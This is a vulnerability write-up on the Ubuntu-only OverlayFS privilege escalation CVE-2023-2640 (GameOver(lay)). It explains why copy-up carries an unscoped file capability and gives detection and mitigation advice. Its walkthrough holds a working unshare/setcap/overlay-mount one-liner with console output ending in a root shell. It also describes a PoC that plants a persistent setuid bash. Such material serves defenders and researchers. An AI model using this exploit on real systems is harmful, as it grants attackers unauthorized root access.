# overlayfs GameOver(lay) LPE (CVE-2023-2640)

> Ubuntu-only OverlayFS bug: an unprivileged user sets a `security.capability` xattr (e.g. `cap_setuid`) on a file inside a user-namespace overlay mount, and copy-up carries it onto the upper file unscoped because Ubuntu's `ovl_do_setxattr` skips the namespace-scoping permission checks.

## Mechanism

!!! note "Why it works"
    CVE-2023-2640 is one half of **GameOver(lay)** (the other being
    CVE-2023-32629), discovered by Wiz Research. It is *not* an upstream Linux
    bug — it exists only because Ubuntu carries downstream ("SAUCE") patches to
    OverlayFS that diverge from mainline.

    Two ingredients combine:

    1. **Ubuntu makes overlay mountable in unprivileged user namespaces.** As
       with CVE-2021-3493, Ubuntu added the ability for an unprivileged user to
       mount OverlayFS inside a user namespace where it holds (namespace-local)
       `CAP_SYS_ADMIN` and `CAP_SETFCAP`.

    2. **Ubuntu's copy-up writes xattrs without re-scoping them.** When copy-up
       duplicates a file's extended attributes, Ubuntu's `ovl_copy_xattr` path
       calls `ovl_do_setxattr`, which on Ubuntu kernels resolves to
       `__vfs_setxattr_noperm` rather than the standard `vfs_setxattr`. The
       difference is decisive: `vfs_setxattr` runs `cap_convert_nscap`, which
       *converts* a `security.capability` blob into a namespace-rooted form and
       enforces that the writer has `CAP_SETFCAP` over the target inode's user
       namespace. The `_noperm` variant **copies the capability blob verbatim**,
       with no conversion and no permission check.

    The exploit therefore is: enter a user namespace, attach a real
    `security.capability` (such as `cap_setuid+eip`) to a file on the lower
    layer, mount the overlay, and trigger copy-up. The capability is written to
    the upper file *unscoped* — i.e. valid in the **init** user namespace. The
    upper file lives on a normal filesystem on the host, so the now-capable
    binary, executed outside the namespace, can call `setuid(0)`.

    The reason this is latent specifically on Ubuntu: Ubuntu's
    `__vfs_setxattr_noperm` path predates the December-2020 upstream hardening
    that tightened `vfs_setxattr` (the same hardening that fixed CVE-2021-3493).
    Ubuntu's private path never received that fix, reopening the hole.

## Walkthrough

The canonical published one-liner (ProjectDiscovery / Nuclei template form):

```sh
unshare -rm sh -c "mkdir -p l u w m && cp test l/ && \
  setcap cap_setuid+eip l/test && \
  mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && \
  touch m/test && u/test && id;"
```

Step by step:

1. `unshare -rm` creates a new **user** namespace (mapping the caller to uid 0
   inside) and a new **mount** namespace, so the unprivileged user can mount
   OverlayFS and use `setcap`.

```console
$ id
uid=1000(user) gid=1000(user) groups=1000(user)
$ unshare -rm   # now euid 0 *inside* the namespace only
# id
uid=0(root) gid=0(root) groups=0(root),65534(nogroup)
```

2. Build the layout and seed the lower layer with a copy of a benign binary
   (`test`), then attach a real file capability to it:

```console
# mkdir -p l u w m
# cp test l/
# setcap cap_setuid+eip l/test
# getcap l/test
l/test cap_setuid=eip
```

3. Mount the overlay with `l` as lower, `u` as upper, `w` as work:

```console
# mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m
```

4. Trigger copy-up by modifying the file through the merged mount. The upper
   copy inherits the capability, but **unscoped** (init-ns valid) because the
   `_noperm` xattr write never ran `cap_convert_nscap`:

```console
# touch m/test
# getcap u/test
u/test cap_setuid=eip
```

5. `u/test` lives on the host filesystem. A binary built to call `setuid(0)`
   then succeeds as real root:

```console
# u/test       # payload: setuid(0); execve("/bin/sh")
# id
uid=0(root) gid=0(root) groups=0(root)
```

A full weaponised PoC (g1vi) instead drops a setuid Python interpreter with
`cap_setuid+eip` and runs `python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'`,
then writes a persistent setuid `/var/tmp/bash`.

!!! warning "Affected versions"
    Ubuntu-specific. Notably Ubuntu 23.04 (kernel `6.2.0`), 22.10 (`5.19.0`),
    22.04 LTS (`5.19.0`, `6.2.0`), plus earlier series carrying the SAUCE
    OverlayFS xattr patches. Non-Ubuntu distributions are not affected by this
    CVE.

## Detection

- Unprivileged process executing `unshare -r`/`unshare -rm` immediately
  followed by `mount -t overlay` and a `setcap`/`setxattr` on the lower file.
- A file gaining a `security.capability` xattr (especially `cap_setuid`,
  `cap_setfcap`, `cap_sys_admin`) in a user-writable overlay `upperdir`.
- `execve` of a file with file capabilities by a non-root user followed by
  `setuid(0)`.

## Mitigation

- Update to the Ubuntu kernels that re-add the permission/scoping check in the
  overlay copy-up xattr path (USN advisories for the GameOver(lay) CVEs).
- Set `kernel.unprivileged_userns_clone=0` (or
  `kernel.apparmor_restrict_unprivileged_userns=1` on newer Ubuntu) to block the
  unprivileged user-namespace mount that the exploit relies on.
- Restrict `mount`/`setcap` in container profiles via seccomp/AppArmor.

## References

- [GameOver(lay): Ubuntu OverlayFS vulnerability impacts 40% of Ubuntu workloads — Wiz](https://www.wiz.io/blog/ubuntu-overlayfs-vulnerability)
- [GameOver(lay) — Local Privilege Escalation in Ubuntu Kernel — ProjectDiscovery](https://projectdiscovery.io/blog/gameover-lay-local-privilege-escalation-in-ubuntu-kernel)
- [Rooting Non-Root Containers with GameOver(lay) — CrowdStrike](https://www.crowdstrike.com/en-us/blog/crowdstrike-discovers-new-container-exploit/)
- [g1vi/CVE-2023-2640-CVE-2023-32629 PoC](https://github.com/g1vi/CVE-2023-2640-CVE-2023-32629)
